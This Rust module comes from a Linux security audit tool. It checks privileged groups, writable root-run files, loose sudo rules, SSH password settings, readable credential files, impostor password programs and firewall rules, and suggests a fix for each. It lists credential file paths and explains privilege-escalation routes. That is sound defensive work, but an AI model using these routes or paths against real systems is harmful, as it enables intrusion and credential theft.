//! How the system is set up: accounts, what root runs, sudo, SSH, private keys and the firewall.
//! Apart from what is said to need root, all of it can be read by any user.

use super::{Level, Weak, quote};
use crate::guard::code;
use crate::guard::programs::matches;
use crate::guard::shell;
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};
use std::fs;
use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};

/// Where to look, and for whom. Tests use folders of their own.
#[derive(Clone)]
pub struct System {
    pub root: PathBuf,
    pub home: PathBuf,
    /// The user that Rasd runs for.
    pub uid: u32,
}

/// Groups whose members can become root or read what they shouldn't, and how.
const GROUPS: &[(&str, Level, &str)] = &[
    ("docker", Level::Serious, "which is as good as being root: a container can be told to change any file here"),
    ("lxd", Level::Serious, "which is as good as being root: a container can be told to change any file here"),
    ("incus-admin", Level::Serious, "which is as good as being root: a container can be told to change any file here"),
    ("disk", Level::Serious, "which can read and write whole disks, past all file rights"),
    ("kmem", Level::Serious, "which can read the kernel's memory"),
    ("shadow", Level::Serious, "which can read everyone's password hashes"),
    ("libvirt", Level::Weak, "which can start virtual machines that use any disk here"),
    ("input", Level::Weak, "which lets every program of that user read all that is typed, passwords included"),
];

/// Files and folders that root reads or runs by itself. A `*` stands for any name.
const ROOTS_OWN: &[&str] = &[
    "etc", "etc/passwd", "etc/shadow", "etc/group", "etc/gshadow", "etc/sudoers", "etc/sudoers.d", "etc/sudoers.d/*", "etc/doas.conf",
    "etc/pam.d", "etc/pam.d/*", "etc/security", "etc/security/*", "etc/crontab", "etc/anacrontab", "etc/cron.d", "etc/cron.d/*", "etc/cron.hourly",
    "etc/cron.hourly/*", "etc/cron.daily", "etc/cron.daily/*", "etc/cron.weekly", "etc/cron.weekly/*", "etc/cron.monthly", "etc/cron.monthly/*",
    "etc/ld.so.conf", "etc/ld.so.conf.d", "etc/ld.so.conf.d/*", "etc/ld.so.preload", "etc/profile", "etc/profile.d", "etc/profile.d/*",
    "etc/bash.bashrc", "etc/environment", "etc/systemd/system", "etc/systemd/system/*", "etc/systemd/system/*.d/*", "etc/udev/rules.d",
    "etc/udev/rules.d/*", "etc/modprobe.d", "etc/modprobe.d/*", "etc/modules-load.d", "etc/modules-load.d/*", "etc/pacman.conf", "etc/pacman.d/hooks",
    "etc/pacman.d/hooks/*", "etc/apt/sources.list", "etc/apt/sources.list.d", "etc/apt/sources.list.d/*", "etc/polkit-1/rules.d", "etc/polkit-1/rules.d/*",
    "etc/ssh/sshd_config", "etc/ssh/sshd_config.d", "etc/ssh/sshd_config.d/*", "etc/NetworkManager/dispatcher.d", "etc/NetworkManager/dispatcher.d/*",
    "root", "boot", "usr", "usr/bin", "usr/sbin", "usr/lib", "usr/local/bin", "usr/local/bin/*", "usr/local/sbin", "usr/local/sbin/*",
    "usr/local/lib/systemd/system", "usr/local/lib/systemd/system/*",
];

/// Folders with system services, the most important first.
const UNITS: &[&str] = &["etc/systemd/system", "run/systemd/system", "usr/local/lib/systemd/system", "usr/lib/systemd/system", "lib/systemd/system"];

/// Files in a home folder that hold keys and passwords.
const KEYS: &[&str] = &[
    ".ssh/*", ".gnupg/private-keys-v1.d/*", ".aws/credentials", ".netrc", ".git-credentials", ".config/git/credentials", ".kube/config",
    ".docker/config.json", ".config/gh/hosts.yml", ".pgpass", ".my.cnf", ".npmrc", ".pypirc", ".cargo/credentials.toml", ".config/rclone/rclone.conf",
];

/// Programs that people type passwords into, or that are trusted with keys.
const TRUSTED: &[&str] = &["sudo", "sudoedit", "su", "doas", "pkexec", "passwd", "ssh", "ssh-add", "ssh-agent", "gpg", "gpg-agent", "login", "polkit", "cryptsetup"];

const CHANGE: &str = "Any program that runs with those rights could change it, and have root run what it wants.";

pub fn text(path: &Path) -> String {
    fs::read(path).map(|b| String::from_utf8_lossy(&b).into_owned()).unwrap_or_default()
}

pub fn group_name(gid: u32) -> String {
    let all = text(Path::new("/etc/group"));
    let name = all.lines().map(|l| l.split(':').collect::<Vec<_>>()).find(|f| f.get(2) == Some(&&*gid.to_string()));
    name.map_or(gid.to_string(), |f| f[0].to_string())
}

struct Account {
    name: String,
    /// Whether no password is asked for. The usual `x` says that it is in another file.
    open: bool,
    uid: u32,
    gid: u32,
}

/// The accounts and groups, to say who may change a file.
struct People {
    accounts: Vec<Account>,
    /// Name, number and members.
    groups: Vec<(String, u32, BTreeSet<String>)>,
    me: u32,
}

impl People {
    fn read(s: &System) -> Self {
        let mut accounts = Vec::new();
        for line in text(&s.root.join("etc/passwd")).lines() {
            let f: Vec<&str> = line.split(':').collect();
            if let [name, password, uid, gid, ..] = f[..]
                && let (Ok(uid), Ok(gid)) = (uid.parse(), gid.parse())
            {
                accounts.push(Account { name: name.into(), open: password.is_empty(), uid, gid });
            }
        }
        let mut groups = Vec::new();
        for line in text(&s.root.join("etc/group")).lines() {
            let f: Vec<&str> = line.split(':').collect();
            if let [name, _, gid, members] = f[..]
                && let Ok(gid) = gid.parse()
            {
                let mut all: BTreeSet<String> = members.split(',').filter(|m| !m.is_empty()).map(String::from).collect();
                all.extend(accounts.iter().filter(|a| a.gid == gid).map(|a| a.name.clone()));
                groups.push((name.to_string(), gid, all));
            }
        }
        People { accounts, groups, me: s.uid }
    }

    fn user(&self, uid: u32) -> String {
        if uid == self.me && uid != 0 {
            return "you".into();
        }
        self.accounts.iter().find(|a| a.uid == uid).map_or(format!("user {uid}"), |a| a.name.clone())
    }

    /// Who but root may change what is at a path, going by itself and every folder above it.
    /// Returns the file or folder that lets them.
    fn who_can_change(&self, root: &Path, path: &Path) -> Option<(PathBuf, String)> {
        let real = fs::canonicalize(path).ok()?;
        let one = |p: &Path| {
            let m = fs::symlink_metadata(p).ok()?;
            if m.uid() != 0 {
                // On some systems, the rules for rights belong to the program that reads them.
                let own = p.ends_with("polkit-1/rules.d") && self.user(m.uid()).starts_with("polkit");
                return (!own).then(|| (p.to_path_buf(), self.user(m.uid())));
            }
            // A link has no rights of its own, and in a folder like `/tmp` one can't touch what is others'.
            if m.is_symlink() || m.is_dir() && m.mode() & 0o1000 != 0 {
                return None;
            }
            if m.mode() & 0o002 != 0 {
                return Some((p.to_path_buf(), "everyone".into()));
            }
            let group = (m.mode() & 0o020 != 0 && m.gid() != 0).then(|| self.groups.iter().find(|g| g.1 == m.gid())).flatten()?;
            let others = group.2.iter().any(|n| n != "root");
            others.then(|| (p.to_path_buf(), format!("group {}", group.0)))
        };
        let above = |p: &Path| p.ancestors().take_while(|a| *a != root).map(Path::to_path_buf).collect::<Vec<_>>();
        // The way there can lead over a link in a folder that others may change.
        let mut all = above(&real);
        all.extend(above(path));
        // The highest one, as it is behind all below.
        all.sort_by_key(|p| p.components().count());
        all.iter().find_map(|p| one(p))
    }
}

/// The files that a pattern below a folder stands for.
fn expand(base: &Path, pattern: &str) -> Vec<PathBuf> {
    let mut all = vec![base.to_path_buf()];
    for part in pattern.split('/').filter(|p| !p.is_empty()) {
        if !part.contains('*') {
            all.iter_mut().for_each(|p| p.push(part));
            continue;
        }
        let inside = all.iter().flat_map(|d| fs::read_dir(d).into_iter().flatten().flatten());
        all = inside.filter(|e| matches(part, &e.file_name().to_string_lossy())).map(|e| e.path()).collect();
        all.sort();
    }
    all.retain(|p| p.symlink_metadata().is_ok());
    all
}

/// The files that a command line runs: the program, and the script if that is an interpreter's.
fn programs_of(root: &Path, line: &str) -> Vec<PathBuf> {
    let mut out = Vec::new();
    for command in shell::commands(line) {
        for words in shell::runs(&command.words) {
            let Some(first) = words.first().filter(|w| w.starts_with('/')) else { continue };
            out.push(first.clone());
            let name = shell::base(first);
            if shell::is_shell(name) || ["python", "perl", "ruby", "node", "php"].iter().any(|i| name.starts_with(i)) {
                out.extend(words[1..].iter().find(|w| !w.starts_with('-')).filter(|w| w.starts_with('/')).cloned());
            }
        }
    }
    out.retain(|p| !p.contains(['%', '$', '*']));
    out.iter().map(|p| root.join(&p[1..])).filter(|p| p.is_file()).collect()
}

/// What system services run as root, each with the service's name.
fn service_programs(root: &Path) -> Vec<(PathBuf, String)> {
    let mut units: BTreeMap<String, String> = BTreeMap::new();
    let mut extra: BTreeMap<String, String> = BTreeMap::new();
    for dir in UNITS {
        for e in fs::read_dir(root.join(dir)).into_iter().flatten().flatten() {
            let name = e.file_name().to_string_lossy().into_owned();
            if let Some(unit) = name.strip_suffix(".d").filter(|u| u.ends_with(".service")) {
                let parts = expand(&e.path(), "*.conf");
                parts.iter().for_each(|p| *extra.entry(unit.to_string()).or_default() += &format!("\n{}", text(p)));
            } else if name.ends_with(".service") {
                units.entry(name).or_insert_with(|| text(&e.path()));
            }
        }
    }
    let mut out = Vec::new();
    for (name, mut unit) in units {
        unit += extra.get(&name).map_or("", |e| e);
        let unit = unit.replace("\\\n", " ");
        let settings: Vec<(&str, &str)> = unit.lines().filter_map(|l| l.trim().split_once('=')).map(|(k, v)| (k.trim(), v.trim())).collect();
        let user = settings.iter().rev().find(|s| s.0 == "User").map_or("", |s| s.1);
        let is_root = matches!(user, "" | "root" | "0") && !settings.iter().any(|s| s.0 == "DynamicUser" && matches!(s.1, "yes" | "true" | "1"));
        for (_, line) in settings.iter().filter(|s| s.0.starts_with("Exec") && !s.0.starts_with("ExecSearch")) {
            let command = line.trim_start_matches(['-', '@', ':', '+', '!', '|']);
            // These two run it with full rights, whoever the user is.
            let full = line[..line.len() - command.len()].contains(['+', '!']);
            if is_root || full {
                out.extend(programs_of(root, command).into_iter().map(|p| (p, name.clone())));
            }
        }
    }
    out
}

/// What scheduled jobs run as root.
fn cron_programs(root: &Path) -> Vec<(PathBuf, String)> {
    let mut out = Vec::new();
    for file in [expand(root, "etc/crontab"), expand(root, "etc/cron.d/*")].concat() {
        let name = file.file_name().unwrap_or_default().to_string_lossy().into_owned();
        for line in text(&file).lines().map(str::trim).filter(|l| !l.starts_with('#')) {
            let skip = if line.starts_with('@') { 1 } else { 5 };
            let mut words = line.split_whitespace().skip(skip);
            if words.next() == Some("root") {
                let command = words.collect::<Vec<_>>().join(" ");
                out.extend(programs_of(root, &command).into_iter().map(|p| (p, format!("scheduled job {name}"))));
            }
        }
    }
    out
}

/// The same for root's own scheduled jobs, which only root can read.
pub fn root_cron_programs(root: &Path) -> Vec<(PathBuf, String)> {
    let mut out = Vec::new();
    for file in ["var/spool/cron/root", "var/spool/cron/crontabs/root"] {
        for line in text(&root.join(file)).lines().map(str::trim).filter(|l| !l.starts_with('#')) {
            let skip = if line.starts_with('@') { 1 } else { 5 };
            let command = line.split_whitespace().skip(skip).collect::<Vec<_>>().join(" ");
            out.extend(programs_of(root, &command).into_iter().map(|p| (p, "root's scheduled jobs".to_string())));
        }
    }
    out
}

/// Why it matters who can change a file.
#[derive(Clone, PartialEq, Eq)]
pub enum Role {
    /// Root reads it, or finds programs in it.
    Own,
    /// A service or a scheduled job of root's runs it.
    RunBy(String),
    /// Every program may take libraries from it, because this file says so.
    Libraries(PathBuf),
}

pub fn run_by(files: Vec<(PathBuf, String)>) -> impl Iterator<Item = (PathBuf, Role)> {
    files.into_iter().map(|(p, by)| (p, Role::RunBy(by)))
}

/// Which of these files others than root may change.
pub fn changeable(s: &System, files: impl IntoIterator<Item = (PathBuf, Role)>) -> Vec<Weak> {
    let people = People::read(s);
    let (mut told, mut looked) = (HashSet::new(), HashSet::new());
    let mut out = Vec::new();
    for (path, role) in files {
        if !looked.insert(path.clone()) {
            continue;
        }
        let Some((at, who)) = people.who_can_change(&s.root, &path) else { continue };
        if !told.insert(at.clone()) {
            continue;
        }
        let shown = at.display();
        let below = if at == path { String::new() } else { format!(", and so {}", path.display()) };
        let place = quote(&at.to_string_lossy());
        let (matters, fix) = match &role {
            // Taking over a folder that is only on the way there, such as someone's home, would do harm.
            Role::Own if path.starts_with(&at) && !at.starts_with(&s.home) && !at.starts_with(s.root.join("home")) => {
                ("which root relies on".to_string(), format!("sudo chown root {place} && sudo chmod go-w {place}"))
            }
            Role::Own => (
                "which root relies on".to_string(),
                format!("{} leads there. Put a copy that belongs to root in its place", quote(&path.to_string_lossy())),
            ),
            Role::RunBy(by) => (format!("which {by} runs as root"), "move the program to /usr/local/bin, owned by root, and change the path in the service or job".into()),
            Role::Libraries(list) => (
                "from which programs of root's may load libraries".into(),
                format!("take the folder out of the list, if nothing needs it there: sudoedit {} && sudo ldconfig", quote(&list.to_string_lossy())),
            ),
        };
        let what = format!("{who} can change {shown}{below}, {matters}");
        out.push(Weak {
            key: format!("change {shown} {who}"),
            // A service with an account of its own is a smaller step.
            level: if at.symlink_metadata().is_ok_and(|m| (1..1000).contains(&m.uid())) { Level::Weak } else { Level::Serious },
            what,
            why: CHANGE.into(),
            fix,
        });
    }
    out
}

/// Files that root relies on and others may change.
fn roots_files(s: &System, out: &mut Vec<Weak>) {
    let own = ROOTS_OWN.iter().flat_map(|p| expand(&s.root, p)).map(|p| (p, Role::Own));
    let mut libraries = Vec::new();
    for list in expand(&s.root, "etc/ld.so.conf.d/*").into_iter().chain([s.root.join("etc/ld.so.conf")]) {
        for dir in text(&list).lines().filter_map(|l| l.trim().strip_prefix('/')) {
            libraries.push((s.root.join(dir), Role::Libraries(list.clone())));
        }
    }
    let run = run_by(service_programs(&s.root)).chain(run_by(cron_programs(&s.root)));
    out.extend(changeable(s, own.chain(libraries).chain(run)));
}

fn accounts(s: &System, out: &mut Vec<Weak>) {
    let people = People::read(s);
    for a in &people.accounts {
        let name = &a.name;
        if a.uid == 0 && name != "root" {
            out.push(Weak {
                key: format!("uid0 {name}"),
                level: Level::Serious,
                what: format!("account {name} has user ID 0, so it is root under another name"),
                why: "No system sets this up by itself. It is a known way to keep a way back in.".into(),
                fix: format!("sudo passwd -l {0}, find out who added it, then remove its line with sudo vipw", quote(name)),
            });
        }
        if a.open {
            out.push(no_password(name));
        }
    }
    for (group, level, how) in GROUPS {
        let Some((_, _, members)) = people.groups.iter().find(|g| g.0 == *group) else { continue };
        for m in members {
            let account = people.accounts.iter().find(|a| a.name == *m);
            // The system's own accounts are in some of these for good reasons.
            if account.is_none_or(|a| a.uid < 1000 || a.uid == 65534) {
                continue;
            }
            out.push(Weak {
                key: format!("group {group} {m}"),
                level: *level,
                what: format!("{m} is in the group {group}, {how}"),
                why: match *group {
                    "input" => "Few programs need it, such as tools for key mapping. Games get their controllers without it.".into(),
                    "docker" => "Malware running as this user gets root without a password. Rootless Docker avoids that.".into(),
                    _ => "Malware running as this user gets those rights without a password.".to_string(),
                },
                fix: format!("sudo gpasswd -d {} {group}, then log in again", quote(m)),
            });
        }
    }
    let socket = s.root.join("run/docker.sock");
    if fs::metadata(&socket).is_ok_and(|m| m.mode() & 0o002 != 0) {
        out.push(Weak {
            key: "docker socket".into(),
            level: Level::Serious,
            what: format!("everyone can control Docker through {}, which is as good as being root", socket.display()),
            why: "A container can be told to change any file here.".into(),
            fix: "sudo chmod 660 /run/docker.sock, and set SocketMode=0660 in docker.socket".into(),
        });
    }
}

fn no_password(name: &str) -> Weak {
    Weak {
        key: format!("empty password {name}"),
        level: Level::Serious,
        what: format!("account {name} has no password, so anyone can log in as it"),
        why: "Whoever sits at this computer, or any program on it, gets in without being asked.".into(),
        fix: format!("sudo passwd {}", quote(name)),
    }
}

/// Accounts without a password, in the file that only root can read.
pub fn shadow(root: &Path) -> Vec<Weak> {
    let open = |l: &str| l.split_once(':').filter(|(n, rest)| !n.is_empty() && rest.starts_with(':')).map(|(n, _)| no_password(n));
    text(&root.join("etc/shadow")).lines().filter_map(open).collect()
}

/// The settings of the SSH server that count, the first of each name.
/// Returns a file or folder of them that can't be read, as others in it could say the opposite.
fn ssh_settings(root: &Path, file: &Path, depth: usize, out: &mut HashMap<String, String>) -> Option<PathBuf> {
    let Ok(content) = fs::read(file) else { return Some(file.into()) };
    let mut closed = None;
    for line in String::from_utf8_lossy(&content).lines() {
        let line = line.split('#').next().unwrap_or("").trim();
        let Some((key, value)) = line.split_once(|c: char| c.is_whitespace() || c == '=') else { continue };
        let (key, value) = (key.to_lowercase(), value.trim_matches(|c: char| c.is_whitespace() || c == '=' || c == '"'));
        match key.as_str() {
            // What follows is only for some.
            "match" => return closed,
            "include" if depth < 8 => {
                for pattern in value.split_whitespace() {
                    let pattern = if pattern.starts_with('/') { pattern.to_string() } else { format!("etc/ssh/{pattern}") };
                    let dir = root.join(pattern.trim_start_matches('/')).parent().map(Path::to_path_buf);
                    let shut = |d: &PathBuf| fs::read_dir(d).is_err_and(|e| e.kind() == std::io::ErrorKind::PermissionDenied);
                    closed = closed.or(dir.filter(shut));
                    for f in expand(root, &pattern) {
                        let inside = ssh_settings(root, &f, depth + 1, out);
                        closed = closed.or(inside);
                    }
                }
            }
            _ => {
                out.entry(key).or_insert_with(|| value.to_string());
            }
        }
    }
    closed
}

/// What of the SSH server's settings can't be read, if something can't.
pub fn closed_ssh(root: &Path) -> Option<PathBuf> {
    ssh_settings(root, &root.join("etc/ssh/sshd_config"), 0, &mut HashMap::new())
}

/// Whether the SSH server runs or is set to start.
pub fn has_ssh(root: &Path) -> bool {
    let wants = ["multi-user.target.wants", "sockets.target.wants"].iter().flat_map(|w| {
        ["sshd.service", "ssh.service", "sshd.socket", "ssh.socket"].map(|u| root.join("etc/systemd/system").join(w).join(u))
    });
    let runs = ["sshd", "ssh"].map(|u| root.join(format!("sys/fs/cgroup/system.slice/{u}.service")));
    wants.chain(runs).any(|p| p.symlink_metadata().is_ok())
}

fn ssh(s: &System, out: &mut Vec<Weak>) {
    let config = s.root.join("etc/ssh/sshd_config");
    let mut set = HashMap::new();
    if !has_ssh(&s.root) || ssh_settings(&s.root, &config, 0, &mut set).is_some() {
        return;
    }
    let is = |key: &str, usual: &str| set.get(key).map_or(usual, |v| v).to_lowercase();
    let asks = is("kbdinteractiveauthentication", &is("challengeresponseauthentication", "yes")) == "yes" && is("usepam", "no") == "yes";
    // With several steps, a password is only one of them.
    let methods = is("authenticationmethods", "any");
    let key_too = methods.split_whitespace().all(|list| list.split(',').any(|m| m.starts_with("publickey")));
    let passwords = !key_too && (is("passwordauthentication", "yes") == "yes" || asks);
    let includes = text(&config).lines().any(|l| l.to_lowercase().starts_with("include"));
    let fix = |lines: &[&str]| match includes {
        // The first value counts, so this goes before the others.
        true => format!("printf '%s\\n' '{}' | sudo tee -a /etc/ssh/sshd_config.d/00-rasd.conf && sudo systemctl reload sshd", lines.join("' '")),
        false => format!("set {} in /etc/ssh/sshd_config, then sudo systemctl reload sshd", lines.join(" and ")),
    };
    if passwords {
        out.push(Weak {
            key: "ssh passwords".into(),
            level: Level::Weak,
            what: "SSH lets people log in with a password".into(),
            why: "Bots try passwords on every SSH server that they find. A key can't be guessed. Make sure that logging in with your key works before you change this.".into(),
            fix: fix(&["PasswordAuthentication no", "KbdInteractiveAuthentication no"]),
        });
    }
    if passwords && is("permitrootlogin", "prohibit-password") == "yes" {
        out.push(Weak {
            key: "ssh root".into(),
            level: Level::Serious,
            what: "SSH lets root log in with a password".into(),
            why: "Everyone knows the name of this account, so its password is all that is left to guess.".into(),
            fix: fix(&["PermitRootLogin prohibit-password"]),
        });
    }
    if is("permitemptypasswords", "no") == "yes" {
        out.push(Weak {
            key: "ssh empty".into(),
            level: Level::Serious,
            what: "SSH lets accounts without a password log in".into(),
            why: "Such an account is open to the whole network.".into(),
            fix: fix(&["PermitEmptyPasswords no"]),
        });
    }
}

/// Whether others than the owner can read a file, with every folder on the way letting them.
/// Folders above the root, which only tests have, don't count.
fn others_can_read(s: &System, people: &People, path: &Path) -> bool {
    let Ok(m) = fs::metadata(path) else { return false };
    let shared = |gid: u32, uid: u32| {
        let owner = people.accounts.iter().find(|a| a.uid == uid).map(|a| &a.name);
        people.groups.iter().find(|g| g.1 == gid).is_some_and(|g| g.2.iter().any(|n| Some(n) != owner && n != "root"))
    };
    let lets = |m: &fs::Metadata, bit: u32| m.mode() & bit != 0 || m.mode() & (bit << 3) != 0 && shared(m.gid(), m.uid());
    m.is_file() && lets(&m, 0o004) && path.ancestors().skip(1).take_while(|d| Some(*d) != s.root.parent()).all(|d| fs::metadata(d).is_ok_and(|m| lets(&m, 0o001)))
}

/// Whether a file is a private key. Only its first line is read.
fn is_private_key(path: &Path) -> bool {
    use std::io::Read;
    let mut start = [0; 64];
    let read = fs::File::open(path).and_then(|mut f| f.read(&mut start));
    read.is_ok_and(|n| String::from_utf8_lossy(&start[..n]).lines().next().is_some_and(|l| l.contains("PRIVATE KEY")))
}

fn keys(s: &System, out: &mut Vec<Weak>) {
    let people = People::read(s);
    for pattern in KEYS {
        for path in expand(&s.home, pattern) {
            if !others_can_read(s, &people, &path) || pattern.starts_with(".ssh") && !is_private_key(&path) {
                continue;
            }
            out.push(Weak {
                key: format!("readable {}", path.display()),
                level: Level::Serious,
                what: format!("other users can read {}, which holds keys or passwords", path.display()),
                why: "Any account on this computer, such as that of a web server, could copy it.".into(),
                fix: format!("chmod 600 {}", quote(&path.to_string_lossy())),
            });
        }
    }
}

/// Programs that stand in the way of the ones that people type their passwords into.
fn impostors(s: &System, out: &mut Vec<Weak>) {
    let mut dirs: Vec<PathBuf> = [".local/bin", "bin", ".cargo/bin"].iter().map(|d| s.home.join(d)).collect();
    dirs.extend(["usr/local/bin", "usr/local/sbin"].map(|d| s.root.join(d)));
    for dir in dirs {
        for name in TRUSTED {
            let path = dir.join(name);
            let real = s.root.join("usr/bin").join(name);
            let Ok(target) = fs::canonicalize(&path) else { continue };
            if !real.exists() || fs::canonicalize(&real).is_ok_and(|r| r == target) {
                continue;
            }
            out.push(Weak {
                key: format!("impostor {}", path.display()),
                level: Level::Serious,
                what: format!("{} can run in place of the system's {name}", path.display()),
                why: "A fake one can take down the password that you type. If you put it there yourself, it is fine.".into(),
                fix: format!("look at it, and remove it if it isn't yours: file {}", quote(&path.to_string_lossy())),
            });
        }
    }
}

/// All that is cheap enough to look at again every few minutes.
pub fn quick(s: &System) -> Vec<Weak> {
    let mut out = Vec::new();
    accounts(s, &mut out);
    roots_files(s, &mut out);
    ssh(s, &mut out);
    keys(s, &mut out);
    impostors(s, &mut out);
    hashes(s, &mut out);
    out
}

/// Password hashes are for root alone.
fn hashes(s: &System, out: &mut Vec<Weak>) {
    for name in ["etc/shadow", "etc/gshadow"] {
        let path = s.root.join(name);
        if fs::metadata(&path).is_ok_and(|m| m.mode() & 0o004 != 0) {
            out.push(Weak {
                key: format!("readable {name}"),
                level: Level::Serious,
                what: format!("everyone can read /{name}, which holds password hashes"),
                why: "Any program here can copy them and try passwords against them.".into(),
                fix: format!("sudo chmod o-r /{name}"),
            });
        }
    }
}

/// One line of the sudo rules, with those that go on in the next line put together.
fn sudo_lines(root: &Path, file: &Path, depth: usize, out: &mut Vec<String>) {
    for line in text(file).replace("\\\n", " ").lines().map(str::trim) {
        let include = ["@include ", "#include "].iter().find_map(|i| line.strip_prefix(i)).map(|f| (f, false));
        let include = include.or(["@includedir ", "#includedir "].iter().find_map(|i| line.strip_prefix(i)).map(|f| (f, true)));
        match include {
            Some((path, all)) if depth < 8 => {
                let path = path.trim().trim_matches('"');
                let path = path.strip_prefix('/').map_or_else(|| file.with_file_name(path), |p| root.join(p));
                // It leaves out names like these, as they may be an editor's.
                let counts = |p: &PathBuf| p.file_name().is_some_and(|n| !n.to_string_lossy().contains('.') && !n.to_string_lossy().ends_with('~'));
                let files = if all { expand(&path, "*").into_iter().filter(counts).collect() } else { vec![path] };
                files.iter().for_each(|f| sudo_lines(root, f, depth + 1, out));
            }
            // `#` with a number is a user's ID.
            _ if line.starts_with('#') && !line[1..].starts_with(|c: char| c.is_ascii_digit()) => {}
            _ => {
                let end = line.find(" #").unwrap_or(line.len());
                out.extend((!line.is_empty()).then(|| line[..end].trim().to_string()));
            }
        }
    }
}

/// Loose sudo rules. Only root can read them.
pub fn sudo(root: &Path) -> Vec<Weak> {
    let mut lines = Vec::new();
    sudo_lines(root, &root.join("etc/sudoers"), 0, &mut lines);
    let settings: Vec<&str> = lines.iter().filter(|l| l.starts_with("Defaults")).map(|l| l.as_str()).collect();
    let targets = settings.iter().any(|l| l.split([' ', ',', '\t']).any(|w| w == "targetpw" || w == "rootpw"));
    let mut out = Vec::new();
    let fix = "sudo visudo, or sudo visudo -f with the file in /etc/sudoers.d".to_string();
    let mut add = |level, key: String, what: String, why: &str| out.push(Weak { key, level, what, why: why.into(), fix: fix.clone() });
    const FREE: &str = "Malware running as this user gets root at once, without knowing the password.";
    for l in settings.iter().filter(|l| l.split([' ', ',', '\t']).any(|w| w == "!authenticate")) {
        add(Level::Serious, format!("sudo {l}"), format!("sudo never asks for a password: {l}"), FREE);
    }
    for line in lines.iter().filter(|l| !l.starts_with("Defaults") && !l.contains("_Alias")) {
        // Such as `%wheel ALL=(ALL:ALL) NOPASSWD: /usr/bin/a, /usr/bin/b`.
        let Some((left, right)) = line.split_once('=') else { continue };
        let who = left.split_whitespace().next().unwrap_or("");
        if who == "root" {
            continue;
        }
        let shown = match who.strip_prefix('%') {
            Some(group) => format!("group {group}"),
            None if who == "ALL" => "everyone".into(),
            None => who.to_string(),
        };
        let right = right.trim();
        // As whom, if that is said. Without it, as root.
        let (target, commands) = match right.strip_prefix('(').and_then(|r| r.split_once(')')) {
            Some((target, rest)) => (target, rest.trim()),
            None => ("root", right),
        };
        if !target.split([':', ',']).next().is_some_and(|t| matches!(t.trim(), "ALL" | "root" | "" | "#0")) {
            continue;
        }
        let (mut free, mut some) = (false, Vec::new());
        for part in commands.split(',') {
            let mut part = part.trim();
            // Tags count until the opposite is said.
            while let Some((tag, rest)) = part.split_once(':').filter(|(t, _)| t.trim().bytes().all(|b| b.is_ascii_uppercase() || b == b'_')) {
                free = match tag.trim() {
                    "NOPASSWD" => true,
                    "PASSWD" => false,
                    _ => free,
                };
                part = rest.trim();
            }
            if free && !part.is_empty() && !part.starts_with('!') {
                some.push(part);
            }
        }
        if some.contains(&"ALL") {
            add(Level::Serious, format!("sudo free {who}"), format!("{shown} can run anything as root without a password"), FREE);
        } else if !some.is_empty() {
            // Only the programs, because arguments can hold secrets.
            let programs: Vec<&str> = some.iter().map(|c| c.split_whitespace().next().unwrap_or(c)).collect();
            add(
                Level::Weak,
                format!("sudo free {who} {}", programs.join(" ")),
                format!("{shown} can run {} as root without a password", programs.join(", ")),
                "That is fine for a program that can only do one thing. Many can be made to start a shell, which is then root's.",
            );
        } else if who == "ALL" && commands.ends_with("ALL") && !targets {
            add(Level::Serious, "sudo everyone".into(), "every account can become root with its own password".into(), "This should be limited to one group, such as wheel or sudo.");
        }
    }
    out
}

/// Whether the rules of the kernel's firewall keep anything from coming in. This only reads them.
/// `None` if they can't be read, which takes root.
pub fn filters(root: &Path) -> Option<bool> {
    let run = |program: &str, args: &[&str]| {
        let out = std::process::Command::new(program).args(args).stdin(std::process::Stdio::null()).output().ok()?;
        out.status.success().then(|| String::from_utf8_lossy(&out.stdout).into_owned())
    };
    // Asking would load these parts of the kernel if they aren't there yet.
    let built_in = || {
        let release = text(Path::new("/proc/sys/kernel/osrelease"));
        text(&Path::new("/usr/lib/modules").join(release.trim()).join("modules.builtin")).contains("/nf_tables.ko")
    };
    let mut known = true;
    if root.join("sys/module/nf_tables").exists() || built_in() {
        match run("nft", &["list", "ruleset"]) {
            Some(rules) if keeps_out(&rules) => return Some(true),
            Some(_) => {}
            None => known = false,
        }
    }
    for (names, program) in [("ip_tables_names", "iptables-legacy"), ("ip6_tables_names", "ip6tables-legacy")] {
        let names = fs::read_to_string(root.join("proc/net").join(names));
        if names.is_ok_and(|n| n.lines().any(|l| l == "filter")) {
            match run(program, &["-S", "INPUT"]) {
                Some(rules) if rules.lines().any(|l| l == "-P INPUT DROP" || ["-A INPUT -j DROP", "-A INPUT -j REJECT"].iter().any(|a| l.starts_with(a))) => return Some(true),
                Some(_) => {}
                None => known = false,
            }
        }
    }
    known.then_some(false)
}

/// Whether a chain for what comes in turns away all that isn't let in, by itself or in one it leads
/// to. A ban of a few addresses is no firewall.
fn keeps_out(rules: &str) -> bool {
    let mut chains: HashMap<&str, Vec<&str>> = HashMap::new();
    let mut name = "";
    for line in rules.lines().map(str::trim) {
        if let Some(n) = line.strip_prefix("chain ") {
            name = n.trim_end_matches(['{', ' ']);
        } else {
            chains.entry(name).or_default().push(line);
        }
    }
    let mut todo: Vec<&str> = chains.iter().filter(|c| c.1.iter().any(|l| l.contains("hook input"))).map(|c| *c.0).collect();
    let mut seen = HashSet::new();
    while let Some(chain) = todo.pop().filter(|_| seen.len() < 1000) {
        if !seen.insert(chain) {
            continue;
        }
        for line in chains.get(chain).into_iter().flatten() {
            let words: Vec<&str> = line.split([' ', ';']).collect();
            let policy = line.contains("hook input") && line.contains("policy drop");
            let after = if words[0] == "counter" { words.get(5) } else { words.first() };
            if policy || after.is_some_and(|w| matches!(*w, "drop" | "reject")) {
                return true;
            }
            todo.extend(words.windows(2).filter(|w| matches!(w[0], "jump" | "goto")).map(|w| w[1]));
        }
    }
    false
}

/// A firewall that is set to run, by name.
pub fn firewall_service() -> Option<&'static str> {
    let services = ["ufw", "firewalld", "nftables", "iptables", "netfilter-persistent", "shorewall", "opensnitchd"];
    let mut ask = std::process::Command::new("systemctl");
    let out = ask.arg("is-active").args(services).stdin(std::process::Stdio::null()).output().ok()?;
    let out = String::from_utf8_lossy(&out.stdout).into_owned();
    out.lines().zip(services).find(|(state, _)| *state == "active").map(|(_, name)| name)
}

/// Signs of harm in a script or in a file that a shell reads at each start.
pub fn shell_signs(text: &str) -> Vec<String> {
    let usual = [code::KEYS, code::PACKED, "names a server"];
    // What comes after the colon is the line itself, which can hold passwords.
    let kind = |s: String| s.split(": ").next().unwrap_or("").to_string();
    let signs = code::script_signs(text).into_iter().filter(|s| !usual.iter().any(|u| s.starts_with(u)));
    signs.chain(code::runs_download(text)).map(kind).collect()
}

